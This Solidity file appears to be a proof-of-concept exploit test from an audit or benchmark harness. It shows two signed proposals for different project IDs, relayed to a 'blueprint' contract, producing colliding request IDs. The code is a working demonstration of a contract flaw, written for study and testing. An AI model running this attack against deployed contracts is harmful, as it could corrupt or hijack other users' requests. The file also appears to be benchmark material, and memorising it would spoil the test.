// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L06_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address signer = vm.addr(0xA11CE);
        address relayer = address(0xBEEF);
        _victim(signer);
        _attacker(relayer);
        _protocol(address(blueprint));

        bytes32 p1 = keccak256("project-one");
        bytes32 p2 = keccak256("project-two");
        string memory recParam = "base64RecParam";
        string memory url = "https://app.crestal.network";

        bytes memory sig1 = _signProposal(p1, recParam, url);
        bytes memory sig2 = _signProposal(p2, recParam, url);

        vm.startPrank(relayer);
        bytes32 req1 = blueprint.createProjectIDAndProposalRequestWithSig(p1, recParam, url, sig1);
        bytes32 req2 = blueprint.createProjectIDAndProposalRequestWithSig(p2, recParam, url, sig2);
        vm.stopPrank();

        assertEq(req1, req2, "proposal requestID collision");
    }

    function _signProposal(bytes32 pid, string memory recParam, string memory url)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestProposalDigest(pid, recParam, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        return abi.encodePacked(r, s, v);
    }
}

